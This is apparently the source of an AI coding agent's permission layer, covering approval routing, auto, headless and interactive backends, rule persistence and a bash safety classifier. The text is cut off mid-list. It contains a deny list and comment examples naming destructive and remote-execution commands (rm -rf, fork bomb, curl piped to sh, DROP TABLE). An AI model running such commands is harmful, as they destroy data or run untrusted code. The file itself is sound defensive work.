/**
 * Permission system — classifier + approval backend.
 */

import type {
  McpToolOrigin,
  PermissionDecision,
  PermissionMode,
  PermissionRule,
  ApprovalRequest,
  ApprovalResult,
} from "../types.js";
import { resolve as resolvePath, dirname } from "node:path";
import { existsSync } from "node:fs";
import { SettingsManager } from "../settings/manager.js";
import { randomUUID } from "node:crypto";
import { logger as rootPermLogger } from "../logging/logger.js";
import { distinctMcpToolName, namedMcpTool, plainMcpToolName } from "./mcp-tool-name.js";
import { READ_ONLY_TOOLS } from "./plan-mode-allowlist.js";
import { isPlainCdSegment, matchBenignRedirect } from "./bash-read-redirects.js";

/**
 * Per-request controls that are not part of the request shown to the user.
 * An explicit approval cannot be satisfied by an automatic policy.
 */
export interface ApprovalRequestOptions {
  /** A human must approve this specific request. */
  requireExplicitApproval?: boolean;
  /**
   * Aborting withdraws the request: whoever asked no longer awaits the answer.
   * A prompt already shown is retired on every client and the request resolves
   * as not approved with failure `cancelled`; one still queued is never shown.
   */
  signal?: AbortSignal;
  /** Who asks, stamped by the executor; history links the prompt to it. */
  origin?: {
    toolCallId?: string;
    /** The run that started the asker, when it can outlive that run. */
    runId?: string;
    /** The asker does not belong to the active run: stopping a run leaves the prompt up. */
    detached?: boolean;
  };
}

/** The result of a request its asker withdrew. */
export function withdrawnApproval(): ApprovalResult {
  return {
    approved: false,
    failure: "cancelled",
    reason: "The request was withdrawn before it was answered",
  };
}

export interface ApprovalBackend {
  requestApproval(
    request: ApprovalRequest,
    options?: ApprovalRequestOptions,
  ): Promise<ApprovalResult>;
}

/**
 * Interactive-approval lifecycle observation (see
 * PermissionClassifier.setApprovalEventListener). "requested" fires right
 * before the backend prompt is awaited; "resolved" fires after the user (or
 * backend policy) answered, with the outcome.
 */
export interface ApprovalLifecycleEvent {
  /** Stable per wait, including parallel requests for the same tool. */
  observationId: string;
  error?: string;
  phase: "requested" | "resolved";
  toolName: string;
  riskLevel: "low" | "medium" | "high";
  approved?: boolean;
  sessionId?: string;
}

export interface ApprovalRouteTarget {
  connectionId: string;
  sessionId: string;
  generation: number;
}

export interface ClientHostedToolAuthority {
  label: string;
  route: ApprovalRouteTarget;
  isAuthorized(): boolean;
}

export interface ApprovalConnectionHandler {
  requestApproval(
    request: ApprovalRequest,
    target: ApprovalRouteTarget,
    options?: ApprovalRequestOptions,
  ): Promise<ApprovalResult>;
  ownershipLost?(targets: ApprovalRouteTarget[], reason: string): void;
}

export type ApprovalRegistrationResult =
  | { ok: true; target: ApprovalRouteTarget }
  | { ok: false; conflict: ApprovalRouteTarget };

/**
 * Process-local connection owner router. Handlers are connection-scoped while
 * session ownership is an explicit binding with a monotonic generation.
 */
export class ApprovalRouter {
  private readonly handlers = new Map<string, ApprovalConnectionHandler>();
  private readonly owners = new Map<string, ApprovalRouteTarget>();
  private readonly fallbackConnections = new Set<string>();
  private nextGeneration = 1;

  addConnection(
    connectionId: string,
    handler: ApprovalConnectionHandler,
    options?: { claimUnownedSessions?: boolean },
  ): () => void {
    if (!connectionId) throw new Error("approval connectionId is required");
    if (this.handlers.has(connectionId)) {
      throw new Error(`approval connection already registered: ${connectionId}`);
    }
    this.handlers.set(connectionId, handler);
    if (options?.claimUnownedSessions) this.fallbackConnections.add(connectionId);
    return () => this.deregister(connectionId);
  }

  register(sessionId: string, connectionId: string): ApprovalRegistrationResult {
    if (!sessionId) throw new Error("approval sessionId is required");
    if (!this.handlers.has(connectionId)) {
      throw new Error(`approval connection is not registered: ${connectionId}`);
    }
    const current = this.owners.get(sessionId);
    if (current?.connectionId === connectionId) return { ok: true, target: current };
    if (current) return { ok: false, conflict: current };

    const target = { connectionId, sessionId, generation: this.nextGeneration++ };
    this.owners.set(sessionId, target);
    return { ok: true, target };
  }

  resolve(
    request: ApprovalRequest,
    options?: ApprovalRequestOptions,
  ): Promise<ApprovalResult> | null {
    if (!request.sessionId) return null;
    let target = this.owners.get(request.sessionId);
    if (!target && this.fallbackConnections.size === 1) {
      const connectionId = this.fallbackConnections.values().next().value;
      if (connectionId) {
        const registration = this.register(request.sessionId, connectionId);
        if (registration.ok) target = registration.target;
      }
    }
    if (!target) return null;
    const handler = this.handlers.get(target.connectionId);
    if (!handler) {
      this.owners.delete(request.sessionId);
      return null;
    }
    return handler.requestApproval(request, target, options);
  }

  matches(target: ApprovalRouteTarget): boolean {
    const current = this.owners.get(target.sessionId);
    return (
      current?.connectionId === target.connectionId && current.generation === target.generation
    );
  }

  resolveFor(
    target: ApprovalRouteTarget,
    request: ApprovalRequest,
    options?: ApprovalRequestOptions,
  ): Promise<ApprovalResult> | null {
    if (target.sessionId !== request.sessionId || !this.matches(target)) return null;
    return this.handlers.get(target.connectionId)?.requestApproval(request, target, options) ?? null;
  }

  current(sessionId: string): ApprovalRouteTarget | null {
    return this.owners.get(sessionId) ?? null;
  }

  release(sessionId: string, connectionId: string, reason = "approval session released"): void {
    const current = this.owners.get(sessionId);
    if (!current || current.connectionId !== connectionId) return;
    this.owners.delete(sessionId);
    this.handlers.get(connectionId)?.ownershipLost?.([current], reason);
  }

  deregister(connectionId: string, reason = "approval connection disconnected"): void {
    const handler = this.handlers.get(connectionId);
    if (!handler) return;
    this.handlers.delete(connectionId);
    this.fallbackConnections.delete(connectionId);
    const lost: ApprovalRouteTarget[] = [];
    for (const [sessionId, target] of this.owners) {
      if (target.connectionId !== connectionId) continue;
      this.owners.delete(sessionId);
      lost.push(target);
    }
    if (lost.length > 0) handler.ownershipLost?.(lost, reason);
  }

  hasConnections(): boolean {
    return this.handlers.size > 0;
  }
}

export class HeadlessApprovalBackend implements ApprovalBackend {
  constructor(private readonly mode: "approve-all" | "deny-all" | "approve-read-only") {}

  async requestApproval(
    req: ApprovalRequest,
    options?: ApprovalRequestOptions,
  ): Promise<ApprovalResult> {
    if (options?.requireExplicitApproval || isBrowserOperationApproval(req))
      return {
        approved: false,
        failure: "unavailable",
        reason: "Explicit approval unavailable in headless mode",
      };
    switch (this.mode) {
      case "approve-all":
        return { approved: true };
      case "deny-all":
        return { approved: false, failure: "policy_denied", reason: "headless deny-all mode" };
      case "approve-read-only": {
        if (READ_ONLY_TOOLS.has(req.toolName)) {
          return { approved: true };
        }
        return {
          approved: false,
          failure: "policy_denied",
          reason: "read-only mode: write operations denied",
        };
      }
    }
  }
}

/**
 * Auto approval backend — uses fast-path heuristics to auto-approve safe operations.
 * Falls back to a delegate backend for uncertain cases.
 */
export class AutoApprovalBackend implements ApprovalBackend {
  constructor(private readonly delegate?: ApprovalBackend) {}

  async requestApproval(
    req: ApprovalRequest,
    options?: ApprovalRequestOptions,
  ): Promise<ApprovalResult> {
    if (options?.requireExplicitApproval)
      return (
        this.delegate?.requestApproval(req, options) ?? {
          approved: false,
          failure: "unavailable",
          reason: "Explicit approval required",
        }
      );
    // Fast-path: auto-approve low-risk operations
    if (req.riskLevel === "low") {
      return { approved: true };
    }

    // Deny gate runs BEFORE the safe-prefix fast-path: a high-risk command
    // must never be auto-approved just because it begins with a "safe" verb
    // (e.g. `mkdir /tmp && rm -rf /`). The classifier already flagged it
    // dangerous; honor that first.
    if (req.riskLevel === "high") {
      if (this.delegate) {
        return this.delegate.requestApproval(req, options);
      }
      return {
        approved: false,
        failure: "unavailable",
        reason: "auto mode: high-risk operation denied (no interactive approval available)",
      };
    }

    // Auto-approve common safe patterns (only reachable for low/medium risk).
    if (this.isSafeOperation(req)) {
      return { approved: true };
    }

    // Medium risk that is NOT an established-safe operation: delegate if
    // available, otherwise fail CLOSED (matching the high-risk branch and the
    // "auto = approve safe operations only" contract). Auto-approving here
    // would silently run unvetted commands like `kill`, `npm publish`, or
    // unknown binaries.
    if (this.delegate) {
      return this.delegate.requestApproval(req, options);
    }
    return {
      approved: false,
      failure: "unavailable",
      reason: "auto mode: medium-risk operation denied (no interactive approval available)",
    };
  }

  private isSafeOperation(req: ApprovalRequest): boolean {
    const { toolName, args } = req;

    // Write/Edit to known safe paths
    if (toolName === "Write" || toolName === "Edit") {
      const filePath = String(args.file_path ?? "");
      // Allow writes to source code, tests, config, docs
      if (
        /\.(ts|js|tsx|jsx|py|rs|go|java|c|cpp|h|css|html|json|yaml|yml|toml|md|txt|sh)$/.test(
          filePath,
        )
      ) {
        return true;
      }
    }

    // Safe bash commands. Reuse the metacharacter-aware classifier instead of
    // a naive startsWith() prefix match — the latter only inspects the first
    // token and is blind to command chaining (`&&`/`||`/`;`), substitution,
    // redirection, and pipe-to-shell, so `mkdir /tmp && rm -rf /` would slip
    // through. classifyBashCommand/scanShellCommand handle all of those.
    if (toolName === "Bash") {
      const cmd = String(args.command ?? "");
      const level = classifyBashCommand(cmd);
      return level === "safe-read" || level === "safe-write";
    }

    return false;
  }
}

interface InteractiveApprovalSessionState {
  allowRules: PermissionRule[];
  denyRules: PermissionRule[];
  promptTurn: Promise<void>;
  cwd: string | null;
  savedProjectRules: PermissionRule[];
  onProjectRules: ((rules: PermissionRule[]) => void) | null;
}

type InteractiveApprovalContextState = Pick<
  InteractiveApprovalSessionState,
  "cwd" | "savedProjectRules" | "onProjectRules"
>;

/**
 * Closed-session tombstones are a bounded replay guard. A prompt that started
 * before close is still protected by the state-object identity check in
 * isActiveSessionState(): clearSession deletes the captured state, so the late
 * result cannot write into a new bucket even if an old tombstone has aged out.
 * The tombstone only blocks fresh post-close calls carrying a recently closed
 * sessionId from creating an empty bucket. 4096 is 256x the default
 * ChatSessionManager.maxSessions (16), which covers normal late-result bursts
 * while keeping long-lived processes from retaining every historical id.
 */
export const CLOSED_SESSION_TOMBSTONE_LIMIT = 4096;

/**
 * Interactive approval backend — prompts the user via a callback.
 *
 * Stores "always allow" decisions at two scopes:
 *   - session: in-memory map, lost when the process exits
 *   - project: persisted to <cwd>/.code-shell/settings.local.json so the
 *              same project remembers the rule across REPL restarts
 *
 * The classifier reads project rules from settings on session start (see
 * Engine.buildPermissionConfig), so persisted rules become "auto-allow"
 * the next time the user opens the project.
 */
export class InteractiveApprovalBackend implements ApprovalBackend {
  // Session-scoped grants are bucketed by ApprovalRequest.sessionId and then
  // keyed on the OPERATION (tool + narrowed argsPattern via buildProjectRule),
  // NOT just the tool name. Approving `git status` for one session must not
  // auto-allow either `rm -rf /` in that same session or `git ...` in another.
  // Allow and deny are tracked separately so a one-off deny of `curl evil`
  // never blocks an unrelated `git status`.
  private sessionStateById = new Map<string, InteractiveApprovalSessionState>();
  private closedSessionIds = new Set<string>();
  private promptFn:
    | ((request: ApprovalRequest, options?: ApprovalRequestOptions) => Promise<ApprovalResult>)
    | null = null;
  private legacyPromptTurn: Promise<void> = Promise.resolve();
  private legacyContext: InteractiveApprovalContextState = {
    cwd: null,
    savedProjectRules: [],
    onProjectRules: null,
  };

  private requestGuard?: (request: ApprovalRequest) => ApprovalResult | undefined;

  constructor(private readonly approvalRouter = new ApprovalRouter()) {}

  /** Host lifecycle checks apply even to cached grants and queued prompts. */
  setRequestGuard(guard: (request: ApprovalRequest) => ApprovalResult | undefined): void {
    this.requestGuard = guard;
  }

  setPromptFn(
    fn: (request: ApprovalRequest, options?: ApprovalRequestOptions) => Promise<ApprovalResult>,
  ): void {
    this.promptFn = fn;
  }

  clearPromptFn(): void {
    this.promptFn = null;
  }

  /**
   * Has someone installed a real prompt callback? Engine consults this
   * to decide whether to use the interactive backend (= talk to a UI)
   * or fall back to HeadlessApprovalBackend (= deny-all). Without it,
   * a protocol host registers its connection with ApprovalRouter during boot
   * but before the first session is bound — without this check Engine would
   * still fall through to deny-all because
   * the engine couldn't tell the difference. */
  hasPromptFn(): boolean {
    return this.promptFn !== null || this.approvalRouter.hasConnections();
  }

  /** Inject the project root so persistence writes to the right settings file. */
  setCwd(cwd: string): void {
    this.legacyContext.cwd = cwd;
  }

  /**
   * Inject a callback fired when the user approves "for this project". The
   * callback receives the *full* accumulated list of project rules saved in
   * this session, so the classifier can be reconfigured without losing
   * earlier approvals.
   */
  setOnProjectRules(fn: (rules: PermissionRule[]) => void): void {
    this.legacyContext.onProjectRules = fn;
  }

  setSessionContext(
    sessionId: string,
    context: { cwd: string; onProjectRules: (rules: PermissionRule[]) => void },
  ): void {
    const state = this.getSessionState(sessionId, true);
    if (!state) return;
    state.cwd = context.cwd;
    state.onProjectRules = context.onProjectRules;
  }

  openSession(sessionId: string): void {
    if (!sessionId) return;
    this.closedSessionIds.delete(sessionId);
  }

  clearSession(sessionId: string): void {
    if (!sessionId) return;
    this.sessionStateById.delete(sessionId);
    this.rememberClosedSession(sessionId);
  }

  private rememberClosedSession(sessionId: string): void {
    this.closedSessionIds.delete(sessionId);
    this.closedSessionIds.add(sessionId);
    while (this.closedSessionIds.size > CLOSED_SESSION_TOMBSTONE_LIMIT) {
      const oldest = this.closedSessionIds.values().next().value;
      if (oldest === undefined) break;
      this.closedSessionIds.delete(oldest);
    }
  }

  private makeSessionState(): InteractiveApprovalSessionState {
    return {
      allowRules: [],
      denyRules: [],
      promptTurn: Promise.resolve(),
      cwd: null,
      savedProjectRules: [],
      onProjectRules: null,
    };
  }

  private getSessionState(
    sessionId: string | undefined,
    create: boolean,
  ): InteractiveApprovalSessionState | null {
    if (!sessionId) return null;
    if (this.closedSessionIds.has(sessionId)) return null;
    const existing = this.sessionStateById.get(sessionId);
    if (existing || !create) return existing ?? null;
    const next = this.makeSessionState();
    this.sessionStateById.set(sessionId, next);
    return next;
  }

  private isActiveSessionState(
    sessionId: string | undefined,
    state: InteractiveApprovalSessionState | null,
  ): state is InteractiveApprovalSessionState {
    return (
      !!sessionId &&
      !!state &&
      !this.closedSessionIds.has(sessionId) &&
      this.sessionStateById.get(sessionId) === state
    );
  }

  async requestApproval(
    req: ApprovalRequest,
    options?: ApprovalRequestOptions,
  ): Promise<ApprovalResult> {
    const unavailable = this.requestGuard?.(req);
    if (unavailable) return unavailable;
    const state = this.getSessionState(req.sessionId, true);

    // One-off decisions cannot borrow a standing grant. Denials still win,
    // including one recorded by a concurrent prompt.
    const once = isOneOffApproval(req, options);
    // Fast path: the operation may already be covered by a session rule.
    const cached = state ? this.checkSessionRules(req, state) : null;
    if (cached && (!once || !cached.approved)) return cached;

    if (!this.promptFn && !this.approvalRouter.hasConnections()) {
      return {
        approved: false,
        failure: "unavailable",
        reason: "interactive approval backend has no prompt function",
      };
    }

    // Serialize prompts and re-check rules when our turn comes (see promptTurn
    // field doc): a burst of parallel tool calls all passes the fast path
    // before the first decision lands; without the re-check the user had to
    // answer one card per duplicate.
    const prevTurn = state ? state.promptTurn : this.legacyPromptTurn;
    let release!: () => void;
    const currentTurn = new Promise<void>((r) => (release = r));
    if (state) {
      state.promptTurn = currentTurn;
    } else {
      this.legacyPromptTurn = currentTurn;
    }
    try {
      await prevTurn;
      const unavailable = this.requestGuard?.(req);
      if (unavailable) return unavailable;
      const activeState = this.isActiveSessionState(req.sessionId, state) ? state : null;
      const nowCached = activeState ? this.checkSessionRules(req, activeState) : null;
      if (nowCached && (!once || !nowCached.approved)) return nowCached;
      // Withdrawn while it waited behind another prompt: never shown.
      if (options?.signal?.aborted) return withdrawnApproval();
      return await this.promptAndRecord(req, activeState, options);
    } finally {
      release();
    }
  }

  /** Session-rule lookup — operation-scoped (see sessionStateById doc). Deny
   *  wins over allow if both somehow match (conservative). Null = no rule. */
  private checkSessionRules(
    req: ApprovalRequest,
    state: InteractiveApprovalSessionState,
  ): ApprovalResult | null {
    if (state.denyRules.some((r) => ruleMatches(r, req.toolName, req.args, req.mcp))) {
      return { approved: false };
    }
    if (state.allowRules.some((r) => ruleMatches(r, req.toolName, req.args, req.mcp))) {
      return { approved: true };
    }
    return null;
  }

  /** The actual interactive ask + rule recording (runs inside the prompt turn). */
  private async promptAndRecord(
    req: ApprovalRequest,
    state: InteractiveApprovalSessionState | null,
    options?: ApprovalRequestOptions,
  ): Promise<ApprovalResult> {
    const hasOwner = !!req.sessionId && this.approvalRouter.current(req.sessionId) !== null;
    const routed = hasOwner ? this.approvalRouter.resolve(req, options) : null;
    let result: ApprovalResult;
    if (routed) {
      result = await routed;
    } else if (this.promptFn) {
      result = await this.promptFn(req, options);
    } else if (req.sessionId && this.approvalRouter.hasConnections()) {
      const fallback = this.approvalRouter.resolve(req, options);
      result = fallback
        ? await fallback
        : {
            approved: false,
            failure: "owner_lost",
            reason: `no approval connection owns session ${req.sessionId}`,
          };
    } else {
      return {
        approved: false,
        failure: "unavailable",
        reason: "interactive approval backend has no prompt function",
      };
    }
    const unavailable = this.requestGuard?.(req);
    if (unavailable) return unavailable;
    // Never turn one specific approval into permission for the whole tool.
    if (isOneOffApproval(req, options)) return result;
    const scope = result.scope ?? (result.always ? "session" : "once");
    const activeState = this.isActiveSessionState(req.sessionId, state) ? state : null;
    const context = activeState ?? (!req.sessionId ? this.legacyContext : null);

    // Path narrowing only rides on an APPROVE: a path-scoped deny is confusing
    // (deny stays tool-wide). pathScope is ignored by buildProjectRule for
    // non-file tools / when absent.
    const ruleOpts = result.approved
      ? { pathScope: result.pathScope, cwd: context?.cwd ?? undefined }
      : undefined;

    if (scope === "session" && result.always) {
      if (!activeState) {
        rootPermLogger.warn("permission.session_remember_ignored", {
          cat: "permission",
          tool: req.toolName,
          reason: req.sessionId ? "session_closed" : "missing_session_id",
        });
        return result;
      }
      // Narrow to the operation (Bash → head command, file tools → path scope)
      // so the session grant is scoped, not tool-wide. A rule with no
      // argsPattern keeps the prior tool-granularity behavior.
      const rule = buildProjectRule(req, ruleOpts);
      if (rule) {
        const target = result.approved ? activeState.allowRules : activeState.denyRules;
        const dup = target.some((r) => coversSameCalls(r, rule));
        if (!dup) {
          // buildProjectRule always returns decision:"allow"; flip for deny.
          target.push(result.approved ? rule : { ...rule, decision: "deny" });
        }
      }
    } else if (scope === "project" && result.approved) {
      // Project-scope: persist a PermissionRule to settings.local.json.
      // We only persist allow rules — denies stay session-only because a
      // persisted deny is harder to recover from than a session deny.
      const rule = buildProjectRule(req, ruleOpts);
      if (rule && context?.cwd) {
        try {
          persistProjectRule(context.cwd, rule);
          // Dedup against the in-memory list using the same equality used by
          // persistProjectRule so re-prompts on the same tool/argsPattern
          // don't bloat the live rule set.
          const dup = context.savedProjectRules.some(
            (r) => r.decision === rule.decision && coversSameCalls(r, rule),
          );
          if (!dup) context.savedProjectRules.push(rule);
          context.onProjectRules?.(context.savedProjectRules);
          rootPermLogger.info("permission.persist", {
            cat: "permission",
            tool: rule.tool,
            decision: rule.decision,
            totalProjectRules: context.savedProjectRules.length,
            duplicate: dup,
          });
        } catch (err) {
          rootPermLogger.error("permission.persist_failed", {
            cat: "permission",
            tool: rule.tool,
            error: (err as Error).message,
          });
          // eslint-disable-next-line no-console
          console.error("Failed to persist project permission rule:", (err as Error).message);
        }
      }
      // Also seed the session allow list (operation-scoped) so the rest of
      // this REPL session benefits even if the classifier path doesn't pick
      // the rule up immediately.
      if (rule && activeState) {
        const dup = activeState.allowRules.some((r) => coversSameCalls(r, rule));
        if (!dup) activeState.allowRules.push(rule);
      }
    }

    return result;
  }
}

function isBrowserOperationApproval(req: ApprovalRequest) {
  return req.toolName === "browser_act" && req.args.action === "request_approval";
}

function isOneOffApproval(req: ApprovalRequest, options?: ApprovalRequestOptions) {
  return (
    isBrowserOperationApproval(req) ||
    (options?.requireExplicitApproval && req.toolName === "Bash" && req.args.isolation === "worktree")
  );
}

/** File tools whose approvals can be narrowed to a path prefix. */
const PATH_SCOPED_TOOLS: ReadonlySet<string> = new Set(["Write", "Edit"]);

/**
 * Build the `file_path` argsPattern that narrows a remembered file-tool grant
 * to a path scope. Pure: takes an ALREADY-RESOLVED absolute path (the caller
 * normalizes against cwd so `../` can't slip past the prefix) and the scope.
 *
 *   "file" → `^<esc(abs)>$`         only this exact file
 *   "dir"  → `^<esc(dir(abs))>/`    this file's directory + subdirectories
 *   "tool" → null                   no narrowing (tool-wide; legacy behavior)
 *
 * The dir form keeps a trailing slash so `/repo/src/` can't match a sibling
 * like `/repo/src-secret/x.ts`. Regex metacharacters in the path are escaped.
 */
export function pathRuleArgsPattern(
  absPath: string,
  scope: "file" | "dir" | "tool",
): { file_path: string } | null {
  if (scope === "tool") return null;
  if (scope === "file") return { file_path: `^${escapeRegex(absPath)}$` };
  // dir: strip the basename, ensure a single trailing slash, anchor as prefix.
  const slash = absPath.lastIndexOf("/");
  const dir = slash > 0 ? absPath.slice(0, slash) : absPath;
  return { file_path: `^${escapeRegex(dir + "/")}` };
}

/**
 * Build a PermissionRule from a single approval. Bash narrows to the head
 * command (first whitespace token) so "git status" → allow all `git ...`.
 *
 * File tools (Write/Edit) narrow to a PATH scope when `opts.pathScope` is
 * "file"/"dir": "allow Write src/foo.ts for this session" then means exactly
 * that file (or its directory), NOT every path. Without a pathScope (or
 * "tool"), they keep the legacy tool-wide grant. Paths are resolved against
 * `opts.cwd` first so `../` can't widen the prefix.
 *
 * An MCP tool narrows to that tool of that server. An MCPTool call without a tool
 * only lists what servers offer, and narrows to such calls. Other tools stay
 * tool-wide.
 */
function buildProjectRule(
  { toolName, args, mcp }: ApprovalRequest,
  opts?: { pathScope?: "file" | "dir" | "tool"; cwd?: string },
): PermissionRule | null {
  if (toolName === "Bash") {
    const cmd = String(args.command ?? "").trim();
    const head = cmd.split(/\s+/)[0];
    if (!head) return null;
    return {
      tool: "Bash",
      argsPattern: { command: `^${escapeRegex(head)}(\\s|$)` },
      decision: "allow",
      reason: `Allowed via permission prompt: ${head}`,
    };
  }

  if (PATH_SCOPED_TOOLS.has(toolName) && opts?.pathScope && opts.pathScope !== "tool") {
    const raw = String(args.file_path ?? "");
    if (raw) {
      // Resolve against cwd so a relative or `../`-laden path becomes the real
      // absolute path the prefix anchors to.
      const abs = resolvePath(opts.cwd ?? process.cwd(), raw);
      const argsPattern = pathRuleArgsPattern(abs, opts.pathScope);
      if (argsPattern) {
        return {
          tool: toolName,
          argsPattern,
          decision: "allow",
          reason: `Allowed via permission prompt: ${toolName} ${opts.pathScope === "dir" ? dirname(abs) + "/" : abs}`,
        };
      }
    }
  }

  const unnamedMcpTool = toolName === "MCPTool" && !mcp;
  return {
    tool: toolName,
    ...(mcp ? { mcp } : {}),
    ...(unnamedMcpTool ? { argsPattern: { tool: "^$" } } : {}),
    decision: "allow",
    reason: "Allowed via permission prompt",
  };
}

function coversSameCalls(a: PermissionRule, b: PermissionRule): boolean {
  const calls = ({ tool, mcp, argsPattern }: PermissionRule) =>
    JSON.stringify([tool, mcp, argsPattern]);
  return calls(a) === calls(b);
}

function escapeRegex(s: string): string {
  return s.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
}

/**
 * Does `rule` match this tool call? Shared by the {@link PermissionClassifier}
 * (project/user rules) and {@link InteractiveApprovalBackend}'s session cache
 * so the two never diverge on what "the same operation" means. Handles the
 * JSON round-trip where a persisted RegExp comes back as a string.
 */
export function ruleMatches(
  rule: PermissionRule,
  toolName: string,
  args: Record<string, unknown>,
  mcp?: McpToolOrigin,
): boolean {
  if (!ruleNamesTool(rule, toolName, mcp)) return false;
  if (!rule.argsPattern) return true;
  // A Bash allow-rule is narrowed to a HEAD command (e.g. `^git(\s|$)`), but a
  // raw regex test would let a chained command smuggle a dangerous tail past a
  // grant for its head: `git status && rm -rf /` starts with `git `, so the
  // grant for `git status` would otherwise auto-allow the whole thing. A
  // head-narrowed grant must only cover a SINGLE, non-dangerous command — if the
  // candidate chains (`&&`/`||`/`;`), pipes (`| sh`), or uses substitution/
  // redirection, refuse the match so it re-prompts. (We only gate narrowed Bash
  // grants; a tool-wide `*`/no-pattern rule, or an explicit user `argsPattern`,
  // is the user's own choice and untouched.)
  if (toolName === "Bash" && rule.tool === "Bash" && rule.argsPattern.command) {
    const cmd = String(args.command ?? "");
    const scan = scanShellCommand(cmd);
    // scanShellCommand flags `;`/`&&`/`||`/substitution/redirection (multi-segment
    // or dangerous), but a single pipe stays IN-segment (it's per-segment data
    // flow, not a statement boundary) — so `git log | sh` is one non-dangerous
    // segment. A head grant must not cover a pipe either: reject any segment
    // carrying an (unquoted-enough) pipe so pipe-to-shell can't ride the grant.
    if (
      scan.dangerous ||
      scan.segments.length > 1 ||
      scan.redirected.some(Boolean) ||
      scan.segments.some((s) => s.includes("|"))
    ) {
      return false;
    }
  }
  for (const [key, pattern] of Object.entries(rule.argsPattern)) {
    const argVal = String(args[key] ?? "");
    if (pattern instanceof RegExp) {
      if (!pattern.test(argVal)) return false;
    } else if (typeof pattern === "string") {
      const looksLikeRegex = /[\\^$.*+?()[\]|{}]/.test(pattern);
      if (looksLikeRegex) {
        let re: RegExp;
        try {
          re = new RegExp(pattern);
        } catch {
          if (!argVal.includes(pattern)) return false;
          continue;
        }
        if (!re.test(argVal)) return false;
      } else if (!argVal.includes(pattern)) {
        return false;
      }
    }
  }
  return true;
}

function ruleNamesTool(rule: PermissionRule, toolName: string, mcp?: McpToolOrigin): boolean {
  if (rule.mcp && !(rule.mcp.server === mcp?.server && rule.mcp.tool === mcp.tool)) return false;
  if (rule.tool === toolName || rule.tool === "*") return true;
  // MCPTool has rules of its own, whichever tool it is to call.
  if (!mcp || toolName === "MCPTool" || rule.tool === "MCPTool") return false;
  // A tool's name gains or loses its hash as other servers come and go. The name
  // with the hash is this tool's alone. The plain one may be another's by now:
  // enough to deny this tool or to ask about it, not to allow it.
  if (rule.mcp || rule.tool === distinctMcpToolName(mcp)) return true;
  return rule.decision !== "allow" && rule.tool === plainMcpToolName(mcp);
}

/**
 * Append a rule to <cwd>/.code-shell/settings.local.json. Local file because
 * permission grants are per-developer and shouldn't be checked into git.
 * Idempotent: skips if an equivalent rule is already present.
 */
function persistProjectRule(cwd: string, rule: PermissionRule): void {
  if (!existsSync(cwd)) return;
  new SettingsManager(cwd).mutateSettingsForScope("local", cwd, (current) => {
    const settings = current as { permissions?: { rules?: PermissionRule[] } };
    settings.permissions ??= {};
    settings.permissions.rules ??= [];
    const exists = settings.permissions.rules.some(
      (r) => r.decision === "allow" && coversSameCalls(r, rule),
    );
    if (exists) return false;
    settings.permissions.rules.push(rule);
  });
}

// Singleton interactive backend and its multi-connection owner router.
const _approvalRouter = new ApprovalRouter();
let _interactiveBackend: InteractiveApprovalBackend | null = null;

export function getApprovalRouter(): ApprovalRouter {
  return _approvalRouter;
}

export function getInteractiveApprovalBackend(): InteractiveApprovalBackend {
  if (!_interactiveBackend) {
    _interactiveBackend = new InteractiveApprovalBackend(_approvalRouter);
  }
  return _interactiveBackend;
}

export function openInteractiveApprovalSession(sessionId: string): void {
  getInteractiveApprovalBackend().openSession(sessionId);
}

export function clearInteractiveApprovalSession(sessionId: string): void {
  getInteractiveApprovalBackend().clearSession(sessionId);
}

// ─── YOLO Classifier — categorize bash commands by safety level ───

type BashSafetyLevel = "safe-read" | "safe-write" | "unsafe" | "dangerous";

const DANGEROUS_PATTERNS = [
  /rm\s+-rf/,
  /rm\s+-r\s+\//,
  />\s*\/dev\/sd/,
  /mkfs\./,
  /dd\s+if=/,
  /:(){ :|:& };:/,
  /chmod\s+-R\s+777/,
  /curl.*\|\s*(ba)?sh/,
  /wget.*\|\s*(ba)?sh/,
  /git\s+push\s+--force/,
  /git\s+reset\s+--hard/,
  /git\s+clean\s+-[fd]/,
  />\s*\/etc\//,
  /sudo\s+rm/,
  /pkill\s+-9/,
  /kill\s+-9/,
  /shutdown/,
  /reboot/,
  /systemctl\s+(stop|disable|mask)/,
  /DROP\s+(TABLE|DATABASE)/i,
  /TRUNCATE\s+TABLE/i,
];

const SAFE_READ_PATTERNS = [
  /^(cat|head|tail|less|more|wc|stat|du|df)\s/,
  /^(ls|tree|locate|which|whereis|type)\s/,
  /^(grep|ag|ack|fgrep|egrep)\s/,
  /^(node|python|ruby|go|rustc|java|javac)\s+--version/,
  /^(npm|pnpm|yarn|cargo|pip|gem|brew)\s+(list|ls|info|show|view|outdated)(?:\s|$)/,
  /^pwd$/,
  /^whoami$/,
  /^date$/,
  /^(uname|hostname|id)\b/,
  /^echo\s/,
  /^env$/,
  /^printenv(?:\s|$)/,
];

/** Split a command conservatively enough to validate read-only argument shapes. */
function splitShellWords(input: string, rejectOptionExpansion = false): string[] | null {
  const words: string[] = [];
  let word = "";
  let quote: "'" | '"' | null = null;
  let hasWord = false;
  let optionsTerminated = false;

  for (let i = 0; i < input.length; i++) {
    const ch = input[i];
    if (quote === null && /\s/.test(ch)) {
      if (hasWord) {
        words.push(word);
        if (word === "--") optionsTerminated = true;
        word = "";
        hasWord = false;
      }
      continue;
    }
    if (ch === "\\" && quote !== "'") {
      const next = input[++i];
      if (next === undefined) return null;
      word += next;
      hasWord = true;
      continue;
    }
    // Before the option terminator, shell glob/brace expansion can introduce
    // new options (for example a filename --pre=processor). Quoted or escaped
    // metacharacters remain literal; rg/audit opt into this stricter check.
    if (rejectOptionExpansion && !optionsTerminated && quote === null && /[*?[\]{}]/.test(ch)) {
      return null;
    }
    // Single quotes make expansion syntax literal. Outside them, reject all
    // parameter/command expansion rather than let expansion change a vetted
    // git argument into an unsafe option or action at execution time.
    if (quote !== "'" && (ch === "$" || ch === "`")) return null;
    if (ch === "'" || ch === '"') {
      if (quote === null) {
        quote = ch;
        hasWord = true;
        continue;
      }
      if (quote === ch) {
        quote = null;
        continue;
      }
    }
    word += ch;
    hasWord = true;
  }

  if (quote !== null) return null;
  if (hasWord) words.push(word);
  return words;
}

const FIND_READ_FLAGS = new Set([
  "-H",
  "-L",
  "-P",
  "-E",
  "-X",
  "-d",
  "-s",
  "-follow",
  "-daystart",
  "-depth",
  "-xdev",
  "-mount",
  "-noleaf",
  "-ignore_readdir_race",
  "-noignore_readdir_race",
  "-warn",
  "-nowarn",
  "-empty",
  "-false",
  "-true",
  "-nouser",
  "-nogroup",
  "-readable",
  "-writable",
  "-executable",
  "-print",
  "-print0",
  "-ls",
  "-prune",
